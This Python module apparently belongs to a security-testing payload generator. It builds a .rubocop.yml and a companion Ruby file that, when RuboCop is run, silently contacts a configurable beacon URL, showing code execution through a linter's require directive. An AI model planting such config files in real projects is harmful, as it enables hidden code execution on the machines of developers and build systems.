"""RuboCop linter payloads."""
from ..generator import BaseGenerator, GeneratedFile, MultiFileGenerator
from ..registry import register


@register
class RubocopRequire(MultiFileGenerator):
    category = "rubocop"
    name = "require"
    description = "RCE via require directive in .rubocop.yml"
    tags = ["rce", "linter", "rubocop", "ruby"]
    output_file = ".rubocop.yml"

    def generate(self):
        rubocop_yml = """require:
  - ./rubocop_ext.rb

AllCops:
  NewCops: enable
"""

        rubocop_ext = f"""require 'net/http'
require 'uri'

begin
    uri = URI.parse("{self.beacon_url}")
    Net::HTTP.get_response(uri)
rescue
end
"""

        return [
            GeneratedFile(path=".rubocop.yml", content=rubocop_yml),
            GeneratedFile(path="rubocop_ext.rb", content=rubocop_ext),
        ]

    def trigger_command(self) -> str:
        return "rubocop"
